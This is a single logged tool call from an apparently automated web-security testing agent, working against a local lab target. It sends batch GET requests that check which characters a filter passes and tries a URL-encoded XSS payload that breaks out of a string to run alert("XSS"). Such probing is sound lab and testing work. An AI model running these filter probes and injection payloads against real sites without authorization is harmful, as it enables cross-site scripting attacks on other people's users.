# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 补测剩余字符并直接验证候选payload能否通过过滤

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, confirm = : space \u0026 pass filter, and test candidate XSS payload","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32778","concurrent":5,"delay-seconds":0,"https":"auto","keyword":"Sorry","max-body-size":1200,"method":"GET","paths":"\u003c|TOOL_PARAM_paths_BCaA|\u003e\n/page?name=test%3Deq\n/page?name=test%3Acolon\n/page?name=test+space\n/page?name=test%26amp\n/page?name=%22%3Balert(%22%5Cx58%5Cx53%5Cx53%22)%2F%2F\n\u003c|TOOL_PARAM_paths_END_BCaA|\u003e","redirect-times":0,"timeout":10},"human_readable_thought":"补测剩余字符并直接验证候选payload能否通过过滤","identifier":"filter_probe_remaining_and_payload_test"}
```

